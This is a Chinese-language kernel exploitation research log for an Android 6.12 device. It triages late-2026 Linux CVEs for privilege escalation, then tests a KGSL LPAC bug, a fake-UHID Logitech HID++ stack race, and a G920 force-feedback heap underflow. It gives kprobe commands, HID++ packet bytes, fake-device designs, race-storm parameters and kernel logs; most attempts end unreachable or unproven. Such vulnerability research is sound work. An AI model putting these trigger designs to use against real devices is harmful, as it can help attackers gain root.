
### 16.14 正确的良性对象：marker

`kgsl_drawobj_cmd_create(..., MARKEROBJ_TYPE)` 分配的是完整的
`struct kgsl_drawobj_cmd`；`hwsched_sendcmd()` 对需要 GPU 的 marker 会执行：

```
obj->drawobj = drawobj;
list_add_tail(&obj->node, &hwsched->cmd_list);
```

marker 的 `type` 是 MARKEROBJ_TYPE（`is_cmdobj()` 为假），但
`drawobj+0x38` 是合法的 `priv` 字段，不是指针。若 LPAC fault 路径选中
marker，`stset 0x10` 只写 `priv`，**不会破坏指针**。这比 syncobj
（+0x38 是 synclist 指针）安全得多，是验证“缺 is_cmdobj 检查”的正确
良性对象。

下一步：让 marker 进入 `hwsched->cmd_list`（需要 marker 被发送到 GPU，
例如 HW fence 或后随真实 cmdobj），再触发 IOMMU fault；fault 本身仍是
风险点，但 bit4 写入是良性的。

### 16.15 运行时 fault 尝试（marker 良性对象）

验证了 GPU 命令路径：

- 顶层 IB 中 `CP_MEM_WRITE` 写入普通 mapped dst：`dst[0]=0xdeadbeef`，说明
  IB 提交、packet 编码、cache clean/invalidate 都正确。
- `CP_INDIRECT_BUFFER_PFD` 指向 mapped 子 IB 时未执行（dst 仍为 0），该
  packet 在当前 gen8 用户 IB 中不可用/格式不符，放弃间接 IB。
- `CP_MEM_WRITE` 写入 `KGSL_MEMFLAGS_GPUREADONLY` 映射时触发
  **write permission fault**：
  `pagefaults` 的 WRITE/PERM 计数增加，dmesg 出现
  `GPU PAGE FAULT: addr=... (write permission fault)`，fault handler 运行。

随后用「LPAC 上下文提交 marker + normal 上下文触发 permission fault」：

- fault 确实发生（pagefaults PERM+1），设备存活；
- 但在 `adreno_hwsched_work` 的 LPAC 路径上布置的 kprobe
  （`+0x71c` fault 检查、`+0x760` 循环、`+0x848` CMDOBJ_FAULT stset）
  **命中数都是 0**。

说明该 permission fault 没有进入包含 `get_active_cmdobj_lpac()` 的
reset/snapshot 分支（或 LPAC marker 不在 `hwsched->cmd_list`/已 retired）。
CVE-2026-57545 的静态缺失检查已确认，但运行时触发路径尚未打通。

下一步需要：
1. 在 `adreno_hwsched_work` 入口/错误码分支打 kprobe，确认该 fault 是否
   进入该函数、走的是哪个 HFI 消息/错误码；
2. 找到会设置 `ADRENO_IOMMU_STALL_ON_PAGE_FAULT` 的 fault 类型（可能是
   GPU hang/context bad，而不是普通 page fault），并让 LPAC marker 在该
   路径上保持 active；
3. 或用 syncobj（HW fence）使 LPAC 非 cmd 对象在 cmd_list 中保持活动，
   但这会把 bit4 写到 `synclist` 指针，风险更高。

### 16.16 HFI/fault 路径定位：卡在 STALL 位

把 `/sys/class/kgsl/kgsl-3d0/ft_pagefault_policy` 设为 `0x2`
（`KGSL_FT_PAGEFAULT_GPUHALT_ENABLE`）后重跑 LPAC marker + fault：

```
lpac_fault: (adreno_hwsched_work+0x71c) fault=0x2
lpac_loop:  0 hits
lpac_sel:   0 hits
pagefaults: ... WRITE 4  PERM 4 ... STALL 0
```

`adreno_hwsched_work+0x71c` 正是：

```
tbz w22, #0x3, 0x6fcd4     ; if (!(fault & ADRENO_IOMMU_STALL_ON_PAGE_FAULT)) skip
```

即 hwsched fault 路径确实走到了，但 `fault=0x2` 不含 bit3（0x8），
LPAC active scan 被跳过。

进一步用 `GPUOBJ_ALLOC` 创建
`SPARSE_VIRT|VBO|VBO_NO_MAP_ZERO` 的 VBO，对未绑定范围做
`CP_MEM_WRITE`，得到的是 **write translation fault**（dmesg 确认），
但仍是 `fault=0x2`、`pagefaults STALL=0`。GPUHALT 策略只是 host 侧
halt，不是 SMMU stall-on-fault。

**结论：CVE-2026-57545 在本机的静态缺失检查成立，但运行时触发
`get_active_cmdobj_lpac()` 需要 `ADRENO_IOMMU_STALL_ON_PAGE_FAULT`
（bit3），本机 App 可触发的 permission/translation fault 都不带该位。
要打通还需找到在本机启用 SMMU stall-on-fault 的方式（厂商/firmware
相关），或另一种会置 STALL 位的 fault 类型；否则该 CVE 在本机
App 路径上不可达。**

（`ft_pagefault_policy` 已恢复为 0x0，设备正常。）

### 16.17 SMMU stall 开启方式核查：本机走 terminate，不走 stall

源码 `kgsl_iommu_set_pf_policy_ctxt()` 的硬件逻辑：

```
if (GPUHALT_ENABLE) {
    if (KGSL_MMU_PAGEFAULT_TERMINATE) {
        CFCFG = 0; HUPCF = 0;   // terminate
    } else {
        CFCFG = 1; HUPCF = 0;   // STALL mode
    }
} else {
    CFCFG = 0; HUPCF = 1;
}
```

且 sysfs 写入只在 `device->state == KGSL_STATE_ACTIVE` 时调用该函数；否则只更新
`mmu->pfpolicy`，不写 SMMU SCTLR。

实测：
- 用后台 GPU workload 保持设备 active，把 `ft_pagefault_policy` 先写 0 再写 2；
- 立即做 LPAC marker + GPU-readonly permission fault；
- `adreno_hwsched_work+0x71c` 命中，但 `fault=0x2`（bit3 仍为 0）；
- `pagefaults` 的 STALL 列始终为 0；`lpac_loop`/`lpac_sel` 仍 0 命中；
- 设备无 debugfs 可读 SMMU SCTLR/MMU features 直接确认。

结合源码：如果 `KGSL_MMU_PAGEFAULT_TERMINATE` 置位，GPUHALT 也会把 CFCFG
清零（terminate），SMMU 不会报 `IOMMU_FAULT_TRANSACTION_STALLED`。本机的
实测行为与该分支一致，**stall-on-fault 在本机不可用**；LPAC active scan
（`get_active_cmdobj_lpac()`）因此不会被调用。

### 16.18 CVE-2026-57545 最终结论

- 静态：本机 `msm_kgsl.ko` 的 `get_active_cmdobj_lpac()` 缺 `is_cmdobj`
  检查，`stset 0x10` 会写到非 cmd drawobj 的 `+0x38`，修复 commit 未包含；
- App 可达性：普通 App 可建 LPAC 上下文、提交 syncobj/bind/marker；
- 运行时：hwsched fault 路径能到 `+0x71c`，但本机 fault flags 不含
  `ADRENO_IOMMU_STALL_ON_PAGE_FAULT`（bit3），SMMU 走 terminate 而不是
  stall；LPAC active scan 不会执行。
- **结论：该 CVE 在本机是“静态存在、运行时不可达”（至少通过 App 可触发的
  permission/translation fault 和 GPUHALT 策略）；除非找到厂商/firmware
  级方式启用 SMMU stall-on-fault，否则不能作为本机 LPE 写原语。**

---

## 17. 2026-11-15..24 最新内核 CVE 批次筛选

### 17.1 数据来源与规模

NVD API v2，`keywordSearch="Linux kernel"`，`pubStartDate=2026-11-15`，
`pubEndDate=2026-11-24`：**516 条** Linux 内核 CVE，其中 **185 条**描述含
use-after-free / OOB / overflow / race / double-free 关键词。已逐条看标题与
子系统，并对重点条目读取完整描述和修复 commit。

### 17.2 本机门槛（配置 + 运行时实测）

- 内核：`6.12.58-android16-6-g142ddad31e60-abogki576095858-4k`，构建
  2026-10-22；SPL 2026-10-01；`panic_on_oops=1`、`panic_on_warn=0`。
- `CONFIG_DEBUG_VM` **未设置**，所以 `VM_BUG_ON*` 不编译；但
  `CONFIG_BUG_ON_DATA_CORRUPTION=y`，真正的 `BUG_ON` 仍会 oops→panic。
- `CONFIG_KASAN=y`，但 cmdline 明确 `kasan=off`，运行时没有 KASAN 报告。
- THP 运行时 `[never]`，shmem `[never]`；f2fs 读取的
  `mm_filemap_add_to_page_cache` trace **2605 条全是 order=0**，没有 large
  folio；此前 `MADV_COLLAPSE` 持续 ENOMEM、buddyinfo 无 order-9。
- `CONFIG_KSM=n`、`CONFIG_HUGETLBFS=n`、`CONFIG_USER_NS=n`、
  `CONFIG_PT_RECLAIM` 不存在（`sync_with_folio_pmd_zap` 不在 kallsyms）、
  `CONFIG_MPTCP=n`、`CONFIG_IP_SCTP=n`、`CONFIG_VHOST_NET=n`、
  `CONFIG_IOMMUFD=n`，无 `/dev/vduse`、无 `/dev/kvm`。
- io_uring：App `io_uring_setup` 返回 ENOSYS、shell 返回 EPERM（seccomp）。
- keyctl/add_key：App ENOSYS、shell EPERM；`vm.unprivileged_userfaultfd=0`。
- SELinux 实测：
  - App（`untrusted_app_27`）只能打开 `/dev/binder`、`/dev/kgsl-3d0`；
    `/dev/uhid`、`/dev/udmabuf`、`/dev/vhost-vsock`、`/dev/net/tun`、
    dma_heap 全部拒绝。
  - shell（uid 2000，`u:r:shell:s0`）额外能开 `/dev/uhid`（还有 kgsl、
    binder），但 `/dev/udmabuf`、`/dev/vhost-vsock`、`/dev/net/tun` 仍拒绝；
    CapEff=0，无 net_raw。
- `/data` 是 f2fs，App 可写；这是本机 App 侧主要的文件系统入口。

### 17.3 本批值得继续跟的候选

| 排名 | CVE | 位置 | 本机入口 | 原语/影响 | 目前状态 |
|---|---|---|---|---|---|
| 1 | CVE-2026-99313 | HID logitech-hidpp `send_receive_buf` | shell + `/dev/uhid` 伪造 Logitech HID++ 设备 | 事件线程把 report 写进另一线程已返回的栈缓冲区：**栈 OOB 写** | 驱动 `CONFIG_HID_LOGITECH_HIDPP=y`；需先让 `hidpp_probe` 绑定；修复 commit `e2aaf2d3ad92`，本机是否已含 October SPL 修复尚未最终确认；**未触发** |
| 2 | CVE-2026-99676 | net socket refcount acquire ordering | App TCP（loopback 即可） | 弱内存序下 established lookup/TIME_WAIT purge 的 **socket UAF** | 修复 `52f5a5ab` 等；6.12 明确受影响；命中窗口极小，需要大量并发 connect/close |
| 3 | CVE-2026-99730 | mm/filemap fault 清理 | App mmap 普通文件 | retry fault 被 fatal signal 打断 + 并发 munmap 释放 mapping，`filemap_invalidate_unlock_shared()` 写已释放 rwsem：**mapping UAF 写** | 修复 `8500faaa`；需要精确安排 folio 锁等待、SIGKILL 和 munmap；进程处于退出路径，利用窗口难 |
| 4 | CVE-2026-99327 | HID roccat kovaplus | shell + `/dev/uhid` | 短 report 越界读（只读） | 驱动 `CONFIG_HID_ROCCAT=y`；信息面很小，优先级低 |
| 5 | CVE-2026-99332 | HID core `s32ton()` | shell + `/dev/uhid` | n==32 左移 UB，不是内存破坏 | 只影响值计算，低 |
| 6 | CVE-2026-99474 | HID hiddev disconnect/release | 需 `/dev/usb/hiddev*` | mutex slow unlock UAF | UHID 不创建 hiddev，节点仅 root；本机不可达 |

### 17.4 本批明确排除的类别

**缺功能/配置（静态就不可达）**

- hugetlb 相关：CVE-2026-99477（`do_pagemap_scan` 的 hugetlb_vma_lock UAF，
  原本是“任意非特权用户、无需配置 huge pages”的好候选）、99506、99507——
  `CONFIG_HUGETLBFS=n`。
- user namespace 相关：CVE-2026-99709（inet frags truesize 回绕导致 socket
  UAF，原本可用 userns + TUN 触发）——`CONFIG_USER_NS=n`，shell 也无
  CAP_NET_ADMIN。
- KSM：CVE-2026-99649/99650/99651/99656——`CONFIG_KSM=n`。
- THP / large folio / deferred split：CVE-2026-99728、99462、99707、99463、
  99461、99643、99665、99666、99667、99669、99668、99727、99647——THP
  与 shmem 均为 `[never]`，f2fs trace 只有 order=0，本机没有可用的 large
  folio。
- 页表回收：CVE-2026-99705（truncate 与 MADV_DONTNEED 竞争，在 DEBUG_VM=n
  时原本可能静默删除仍映射的 folio）、99735（MGLRU stale PTE 指针）——
  两者都依赖 `CONFIG_PT_RECLAIM` / `zap_empty_pte_table()`；本机该功能
  不存在（`sync_with_folio_pmd_zap` 缺失），99705 的 `Fixes:` 也直接指向
  引入 PT_RECLAIM 的 `6375e95f381e`。
- io_uring：CVE-2026-99804、99800、99801、99798、99797、99796、99799、
  99802、99803——App ENOSYS、shell EPERM，seccomp 已阻断。
- keyring/assoc_array：CVE-2026-99566、99567——keyctl 被 seccomp 阻断。
- MPTCP / SCTP：CVE-2026-99460、99634、99603、99582、99583、99758——
  配置未开。
- 其它缺配置：CVE-2026-99662/99661（GUP 零页/32 位溢出，缺 OrangeFS 等
  调用者；本机 64 位）、CVE-2026-99485（amdxdna）、99591/99568（IOMMU）、
  99515（iommufd）、99635/99686/99683（vhost/vduse，配置或 SELinux 不允许）。

**缺权限/入口（本机 App/shell 到不了）**

- 原始套接字 / CAP_NET_ADMIN：CVE-2026-99320（rawv6 UAF）、99767/99774/
  99775/99786（xfrm/IPsec）、99672/99674/99670/99671/99673（CAN）、
  99294/99402（netfilter）、99638/99636/99688/99457/99401（qdisc/rtnetlink）、
  99284（skb_zerocopy，需 CAP_NET_ADMIN）、99725（cipso）。
- 挂载类文件系统：NFS/NFSD（99367-99378、99528、99553、99366、99310）、
  SMB client（99292、99380-99389、99426、99525、99526 等）、ksmbd
  （99289-99565 一批）、overlayfs（99414-99425）、9p（NET_9P=m 但无
  `CONFIG_9P_FS`，且需 mount）、fuse（99293，需 mount + io_uring）、
  xfs/ntfs/udf/ufs（无对应挂载）。
- 硬件/总线：ALSA USB（99318、99608-99613 等）、media USB（99297-99555）、
  USB xhci/gadget（99308、99449）、wifi/蓝牙驱动（99452、99529、99560、
  99577、99768、99771 等）、RDMA/nvme/scsi/s390/PPC KVM（需设备或平台）。
- 需要设备解绑/umount/root：landlock 99514（需 umount）、PM EM 99519（需
  设备 unregister）、memcg 99697（需 memcg 死亡）、blk-crypto 99558、
  fsverity 99476（只影响 ext4/btrfs，本机 /data 是 f2fs）。

**仅 DoS / 信息面很小**

- f2fs 99584（`folio->mapping` NULL deref，panic_on_oops=1 会重启，但不是
  写原语）、fuse 99293、xhci 99308、vhost-vsock 99635（内存耗尽）、
  vringh 99722（CPU 自旋）、assoc_array 99566/99567（BUG_ON，且入口被
  seccomp 挡住）、roccat 99327（OOB 读）、picoLCD 99328（分配失败路径）。

### 17.5 结论与下一步

本批 516 条里**没有出现比现有 99489（读原语）/ 99491（既有完整 LPE）更
干净的 App 可达写原语**。最值得投入的新方向是：

1. **CVE-2026-99313（shell + UHID → hidpp 栈写）**。这是本批唯一一个
   入口在本机 shell 可达、且直接写内核栈的候选。下一步先写一个**只绑定、
   不触发竞态**的 UHID Logitech HID++ 探针：用 VID 0x046d + 一个受支持
   PID 创建设备，记录 `hidpp_probe` 发出的 GET_REPORT/OUTPUT 序列，
   确认驱动能绑定、`send_mutex`/`send_receive_buf` 路径确实被使用。确认
   绑定后再核查本机内核是否已含 `e2aaf2d3ad92` 修复，最后才设计带
   panic 保护的竞态触发。
2. **CVE-2026-99730 / 99676** 作为备选：都是真实的 UAF，但命中窗口和
   利用条件比 99313 苛刻得多；在 99313 走不通时再投入。
3. 继续遵守原有约束：不复用 GPL-2.0-only 代码；99491 不重做；57545 的
   “静态存在、运行时不可达”结论保留；任何新 UAF 触发前先做无破坏的
   绑定/路径探针，并准备重启后的恢复步骤。

---

## 18. CVE-2026-99313 实测：驱动可绑定、修复缺失、竞态尚未打通

### 18.1 安全绑定（无物理设备）

用自制 UHID 设备模拟 Logitech G403（`bus=USB, VID=0x046d, PID=0xc082`），
report descriptor 同时声明 input/output/feature report 0x10（6 字节）和
0x11（19 字节），使 `hidpp_validate_device()` 在 **output** report 表中看到
0x10/0x11，从而通过 `HID++ capable` 检查。

由 shell（uid 2000，`u:r:shell:s0`）打开 `/dev/uhid` 创建；dmesg 确认：

```
logitech-hidpp-device 0003:046D:C082.xxxx: hidraw1: USB HID v1.00
  Device [logi-hidpp-probe] on usb-probe/0
logitech-hidpp-device 0003:046D:C082.xxxx: HID++ x.y device connected.
```

驱动确实绑定为 `logitech-hidpp-device`。实测驱动的同步命令：

- FAP long `11 ff 00 01 00 05 ...`（root get feature 0x0005，设备名）
- RAP short `10 ff 00 11 00 00 5a`（root get protocol version）
- RAP short `10 ff 81 07 ...` / `10 ff 81 0d ...`（HID++ 1.0 电池查询）

对我们的正常/错误应答，驱动分别打印 `HID++ 1.0` 或 `HID++ 0.0`（风暴
应答抢先时），说明 `send_mutex` / `send_receive_buf` / raw event 路径
被真实执行。**shell + UHID 入口成立，无需物理 Logitech 设备。**

### 18.2 修复缺失确认

`hidpp_device` 的 BTF 布局：

```
send_mutex        offset 0x10
send_receive_buf  offset 0x40
```

用 kprobe 在真实回调 `hidpp_remove` 入口读取
`hdev->dev.driver_data`（0x1968）→ `hidpp` → `send_receive_buf`：

```
p:hidpp_rm hidpp_remove send_buf=+0x40(+0x1968(%x0)):x64
```

设备销毁时 trace 得到：

```
hidpp_rm: send_buf=0xffffffc1036b9ce8
```

这是一个内核栈指针，不是 NULL。修复 commit `e2aaf2d3ad92` 会在
`hidpp_send_message_sync()` 退出时把 `send_receive_buf` 清成 NULL；
本机在最后一条同步命令早已返回后仍保留栈指针，说明**修复未回合**，
运行内核仍是易受攻击版本。

（`hidpp_send_message_sync`、`hidpp10_query_battery_status`、
`hidpp_raw_event` 这几个符号在本机 LTO 构建中不触发 kprobe，应该是被
内联/克隆；`hidpp_remove` 是真实函数指针回调，故用它做修复检查。）

### 18.3 竞态尝试

构造了两种风暴（`hidpp_probe 0xc082 storm` / `multi N`）：

- 6 个线程持续发送 `UHID_INPUT2` short report：
  - `10 ff 41 ...`（connect event，触发 `hidpp_connect_event`）
  - `10 ff 00 11 ...`（root protocol 问题的匹配应答）
  - `10 ff 81 07 ...` / `10 ff 81 0d ...`（电池问题匹配）
  - `10 ff 00 01 ...`（第一条 root feature 问题的匹配；跨上下文窗口用）
- 风暴只在每条设备的**第一条 SET_REPORT 之后**启用：此时驱动已经把
  `send_receive_buf` 存好，避开第一条命令的 NULL 窗口；再由 reader 延迟
  200µs 再回 SET_REPORT_REPLY，给风暴线程抢在**第二条命令**（connect
  event 的 root protocol，跑在 system_wq）开始前进入发送状态。
- 单设备：6 秒，约 **286 万**条 input report、约 **7.3 万**条驱动命令；
  无 oops、无 stack/KASAN 信息。
- 多设备：顺序创建/应答/销毁 **300** 个假 G403，每个设备独立走一遍
  “UHID workqueue 第一条命令 → system_wq connect_event 第二条命令”的
  跨上下文窗口；约 **700 万**条 input report。测试期间
  `panic_on_oops=0`（结束后恢复 1），没有 oops/BUG/stack trace，设备
  持续运行。

跨上下文窗口的写目标是**第一条命令的 64 字节 `struct hidpp_report`
栈槽**。第一条命令的 UHID workqueue 线程此时正阻塞在 `flush_work()`；
该槽位在当前 SP 之下，属于已经返回的
`hidpp_get_device_name()`/`hidpp_root_get_feature()` 死栈帧。风暴命中
时写入的是这个死槽位；下一次 probe 又以同样的调用路径把这个槽位当作
自己的 response buffer 重新写入，因此没有观察到返回地址/栈 canary
被破坏。

### 18.4 结论

- **CVE-2026-99313 在本机是真实、未修复、shell/UHID 可达的 bug**；
  这是本批唯一做到入口验证的候选。
- 但作为 LPE 写原语**尚未打通**：窗口极窄，64 字节写入落在死栈槽，
  同路径的下一次 probe 会覆盖它；700 万条 report / 300 个设备没有
  产生崩溃或可观测破坏。
- 若要继续，需要设计“让死槽位被不同调用深度的 work item 复用”的
  栈布局策略（或栈喷雾），而不是继续加大 report 数量；成本高、成功
  率不确定。
- 因此把 99313 从“最值得投入的新方向”降级为“live bug，利用未证明”；
  99730/99676 仍未实测，保持备选。测试结束后已恢复
  `panic_on_oops=1`、`kptr_restrict=2`、关闭 tracing，并删除自建的
  hidpp kprobe；lpac 旧 probe 已禁用保留。

---

## 19. CVE-2026-99313 继续设计：同线程响应槽与关闭结论

### 19.1 让驱动走完整设备名序列

之前的 error 应答让 `hidpp_get_device_name()` 在第一条 root get feature
后立即返回。新增 `name` / `namesafe` 模式，正常应答 HID++ 2.0 设备名序列：

- root get feature page 0x0005 → 返回 feature_index=1, type=3
- get count（feat=1, func=0x00）→ 返回 name length=0x0c
- get name（feat=1, func=0x10）→ 返回 name 字节

`namesafe`（无风暴）实测 dmesg：

```
logitech-hidpp-device ...: hidraw1: USB HID v1.00
  Device [Logitech ABCDEFGHIJKL] on usb-probe/0
```

说明三条同步命令确实在 probe 线程上连续执行，设备名被完整读取。

### 19.2 响应槽地址实测：同线程是同一个槽

用 kprobe 记录 `hidpp_send_fap_command_sync()` 的 response 指针（x5）：

```
p:hidpp_fap hidpp_send_fap_command_sync feat=%x1 func=%x2 resp=%x5
```

namesafe 的 trace：

```
hidpp_get_device_name+0x0/0x2fc
hidpp_fap: feat=0x0 func=0x0  resp=0xffffffc0fa239898   (root get feature)
hidpp_fap: feat=0x1 func=0x0  resp=0xffffffc0fa239898   (get count)
hidpp_fap: feat=0x1 func=0x10 resp=0xffffffc0fa239898   (get name)
```

三条命令使用**完全相同**的 64 字节 response 槽（同一个
`struct hidpp_report response`，编译器在 `hidpp_get_device_name` 的栈帧里
只分配了一份）。因此：

- 命令 N 的 stale `send_receive_buf` == 命令 N+1 的当前 response 槽；
- 竞态窗口里的 `*answer = *report` 写的是**下一条命令自己的 response
  缓冲区**，随后驱动的 `*response = *message` 又会覆盖它；
- 同线程窗口因此是**在界内**的，不会产生额外的栈破坏。

### 19.3 跨线程窗口：槽是死的，且栈被零初始化

风暴里的 connect event 确实会让 connect_event 的命令插到 name 序列中间
（实测命令顺序 1 root feature → 2 get count → 3/4/5 connect_event
root protocol/battery → 7 name chunk），所以 stale 指针可以是另一个
kworker 的 response 槽。

但该槽位于 probe 线程已经返回的 `hidpp_get_device_name()` 栈帧里；probe
线程此时阻塞在 `flush_work()`，当前 SP 在槽之上，槽在当前活动帧之下：

- 槽里没有活跃的指针/返回地址；
- 后续函数的前导会重新保存 x29/x30，局部变量受
  `CONFIG_INIT_STACK_ALL_ZERO=y` 保护（编译器对自动变量做零初始化），
  死槽不会在后续函数中被当作未初始化指针/返回地址读取；
- 下一次 probe 又会在同一地址分配 response 槽并写入自己的 message，
  覆盖竞态写入。

### 19.4 response 字段的用途都是收敛的

`struct hidpp_report` 是 64 字节纯数据（union fap/rap），没有指针；
`*answer = *report` 写入正好 64 字节，不会空间溢出到相邻局部。逐项检查
response 字段的用途：

- feature index/type：u8，作为后续命令的 feature index，不索引内存；
- name length：u8，`kzalloc(len+1)`，copy count 受 `len_buf` 限制；
- name chunk count：由 response report_id 决定，最大 60，受 `len_buf` 限制；
- battery 值：power_supply 属性；
- FF slot：`if (slot > 0 && slot <= data->num_effects)` 后再写
  `effect_ids[slot-1]`，在界内；
- `g920_get_config` 的 `num_effects`：u8 减法后作为 `kcalloc` 大小，
  分配与后续检查使用同一个字段，不产生数组越界。

复核 `hidpp_unifying_get_name()` 后，之前认为的 **Unifying 名字长度越界读
并不成立**（见第 21 节）：函数实际是

```c
len = response.rap.params[1];
if (2 + len > sizeof(response.rap.params))
    return NULL;
if (len < 4)
    return NULL;
name = kzalloc(len + 1);
memcpy(name, &response.rap.params[2], len);
```

`struct rap.params` 是 60 字节，检查保证 `2 + len <= 60`，所以
`&params[2] + len` 不会越过 params 数组；`kzalloc(len + 1)` 也足够。
该候选撤回。FF 的 `effect_ids[wd->params[0]-1]` 下溢（find_effect
返回 0 时写 -1）是另一个**设备可控、与竞态无关**的 bug，不是 99313。

### 19.5 实测结果

- `name` 风暴：6 秒，约 300 万条 input report；驱动设备名变成
  `Logitech AAADEFGHIJKL`（风暴 short 应答给出 AAA，reader long 应答补
  DEFGHIJKL），说明风暴确实在 name 序列的窗口里被消费；无 oops、无
  stack/KASAN 信息，驱动保持正常。
- 结合 18.3 的 300 设备多轮测试：没有一次崩溃或可观测破坏。
- 测试结束已恢复 `panic_on_oops=1`、`kptr_restrict=2`、关闭 tracing，
  删除全部自建 hidpp kprobe。

### 19.6 结论：99313 的 LPE 路线关闭

在本机内核（6.12.58，`INIT_STACK_ALL_ZERO=y`，LTO 构建）上：

- 同线程 response 槽被编译器复用为当前命令的 response，竞态写入在界内；
- 跨线程 stale 槽位于死栈帧，且后续栈使用被零初始化/前导覆盖，没有活跃
  指针或返回地址可打；
- response 字段本身没有指针，所有索引/长度用途都有界；Unifying 名字
  长度也有 `2 + len > sizeof(params)` 检查（第 21 节），没有越界读。

因此 **CVE-2026-99313 是一个真实、未修复、shell/UHID 可达的时空栈 UAF，
但在本机配置下没有可证明的写原语或控制流原语**；继续加大风暴/设备数量
不会改变这个结论。保留为 KASAN 类/DoS 级 bug，不再作为 LPE 主路线。

后续更有价值的两个方向（都来自同一个 fake HID++ 设备的信任面）：

1. **G920 FF `effect_ids[-1]` 下溢**：让 GET_INFO 返回 `params[0]=0/1`，
   upload 应答返回 slot=0，使用户态 erase 时 `find_effect()` 返回 0，
   触发 `effect_ids[-1] = -1` 的 4 字节堆下溢。需要 fake G920（带
   input/FF 的 descriptor + FF 命令应答），是确定性的、不依赖竞态。
2. ~~**Unifying/DJ 路径的 name-length 栈越界读**~~：**已撤回**。6.12.58
   的 `hidpp_unifying_get_name()` 有 `2 + len > sizeof(response.rap.params)`
   检查，len 最大 58，拷贝不会越过 60 字节 params 数组；不是越界读
   （详见第 21 节）。

99730 / 99676 仍未实测；在 99313 关闭后，优先级回到这两项或上述 FF
下溢。

---

## 20. G920 FF 下溢实测：被 `hid_is_usb()` 阻断

### 20.1 构造 fake G920

在 `<workspace>/reach/hidpp_probe.c` 增加
`g920` / `g920safe` 模式：

- VID/PID = `0x046d/0xc262`（`USB_DEVICE_ID_LOGITECH_G920_WHEEL`，对应
  `HIDPP_QUIRK_CLASS_G920 | HIDPP_QUIRK_FORCE_OUTPUT_REPORTS`）；
- 新 descriptor：Generic Desktop Joystick 输入 + HID++ vendor 报告
  `0x10/0x11/0x12`（0x12 为 63 字节 payload，支持 autocenter 的 18 参数
  very-long 命令）；
- responder 增加 FF feature（fi=3）应答：
  - `GET_INFO` 0x01 → slots=2（`num_effects = 1`）
  - `RESET_ALL` 0x11 → success
  - `DOWNLOAD_EFFECT` 0x21 → slot=0（不记录 effect_ids）
  - `DESTROY_EFFECT` 0x41 → success（必须成功，才能走到
    `effect_ids[params[0]-1]`）
  - `GET_APERTURE` 0x51 → 900；`GET_GLOBAL_GAINS` 0x71 → 0xffff
  - `SET_APERTURE`/`SET_GAINS` 0x61/0x81 → success

### 20.2 实测：驱动绑定并走完 g920_get_config

`g920safe`（只创建、不 upload/erase）输出确认：

- UHID 输出/输入完成了 name 序列，dmesg：
  `input: Logitech ABCDEFGHIJKL as .../input33`
  `logitech-hidpp-device 0003:046D:C262.xxxx: input,hidraw1: USB HID v1.00 Joystick [Logitech ABCDEFGHIJKL] on usb-probe/0`
- 驱动随后发送 FF feature 命令，全部被正常应答：
  `11 ff 00 01 81 23`（root get feature page 0x8123）
  `11 ff 03 01`（GET_INFO）
  `11 ff 03 11`（RESET_ALL）
  `11 ff 03 51`（GET_APERTURE）
  `11 ff 03 71`（GET_GLOBAL_GAINS）
  `12 ff 03 21 ...`（VERY_LONG autocenter DOWNLOAD）
- 也就是说 `g920_get_config()` 已经跑通，`data->num_effects=1`，
  autocenter slot=0。

### 20.3 阻断点：`hidpp_ff_init()` 的 USB 检查

紧接着 dmesg：

```
logitech-hidpp-device 0003:046D:C262.xxxx: device is not USB
logitech-hidpp-device 0003:046D:C262.xxxx: Unable to initialize force feedback support, errno -19
```

`hidpp_ff_init()` 第一条检查是：

```c
if (!hid_is_usb(hid)) {
    hid_err(hid, "device is not USB\n");
    return -ENODEV;
}
```

而 6.12.58 的 `drivers/hid/usbhid/hid-core.c` 里：

```c
bool hid_is_usb(const struct hid_device *hdev)
{
    return hdev->ll_driver == &usb_hid_driver;
}
```

UHID 设备的 `ll_driver` 是 `uhid_hid_ll_driver`，不是 `usb_hid_driver`，
所以 UHID 无论 `bus=BUS_USB` 都过不了这个检查。即使绕过它，
`hidpp_ff_init()` 还会执行：

```c
udesc = &(hid_to_usb_dev(hid)->descriptor);
```

UHID 的 `hdev->dev.parent` 不是 USB interface，`hid_to_usb_dev()` 会得到
无效指针。**G920 FF 路径本质上要求真实 usbhid 设备。**

### 20.4 本机可用的替代入口

- `CONFIG_USBIP_CORE`、`CONFIG_USB_DUMMY_HCD` 均未设置；`/dev/raw-gadget`
  也不存在；configfs 的 `f_hid` 只是设备侧 gadget，不能让本机内核以
  usbhid 身份绑定。因此没有纯软件的本机 USB HID 注入路线。
- 要实测 `effect_ids[-1]` 下溢，需要：
  1. 真实/可编程 USB HID 设备（VID 0x046d/PID 0xc262，响应 FF 命令），
     通过 OTG 接到手机上，让手机内核以 usbhid 绑定；或
  2. 研究用内核补丁/模块同时伪造 `ll_driver` 和 USB parent（会破坏
     “stock 内核”前提，只能验证 bug，不能作为 LPE 证据）。
- 在 stock 内核 + shell/UHID 路径下，FF 下溢不可达。该 bug 本身仍真实：
  `find_effect()` 返回 0 时 `effect_ids[-1] = -1` 是 4 字节堆下溢，但需要
  上面的硬件入口。

### 20.5 Unifying name-length 复核（撤回）

FF 下溢在无 USB 硬件时无法继续。随后复核了上一轮提出的
**Unifying name-length 栈越界读**：6.12.58 的
`hidpp_unifying_get_name()` 实际有边界检查，`len` 最大 58，
`&response.rap.params[2] + len` 不会越过 60 字节 params 数组，**不是
越界读**。该候选撤回，详见第 21 节。

测试文件：`<workspace>/reach/hidpp_probe.c`
（`g920` / `g920safe` 模式）；日志：
`<workspace>/reach/hidpp_g920safe.log`。
测试后 `panic_on_oops=1`、`kptr_restrict=2`，未新增 kprobe。

---

## 21. Unifying name-length "越界读" 复核：假设不成立，撤回

### 21.1 实际源码（Linux 6.12.58）

`hidpp_unifying_get_name()`（`drivers/hid/hid-logitech-hidpp.c`）：

```c
static char *hidpp_unifying_get_name(struct hidpp_device *hidpp_dev)
{
	struct hidpp_report response;
	u8 params[1] = { HIDPP_DEVICE_NAME };
	char *name;
	int len;

	ret = hidpp_send_rap_command_sync(hidpp_dev,
			REPORT_ID_HIDPP_SHORT,
			HIDPP_GET_LONG_REGISTER,
			HIDPP_REG_PAIRING_INFORMATION,
			params, 1, &response);
	if (ret)
		return NULL;

	len = response.rap.params[1];

	if (2 + len > sizeof(response.rap.params))
		return NULL;

	if (len < 4) /* logitech devices are usually at least Xddd */
		return NULL;

	name = kzalloc(len + 1, GFP_KERNEL);
	if (!name)
		return NULL;

	memcpy(name, &response.rap.params[2], len);

	/* include the terminating '\0' */
	hidpp_prefix_name(&name, len + 1);

	return name;
}
```

### 21.2 边界计算

- `struct rap { u8 sub_id; u8 reg_address; u8 params[60]; }`，
  `sizeof(response.rap.params) == 60`。
- `len = response.rap.params[1]`，随后检查
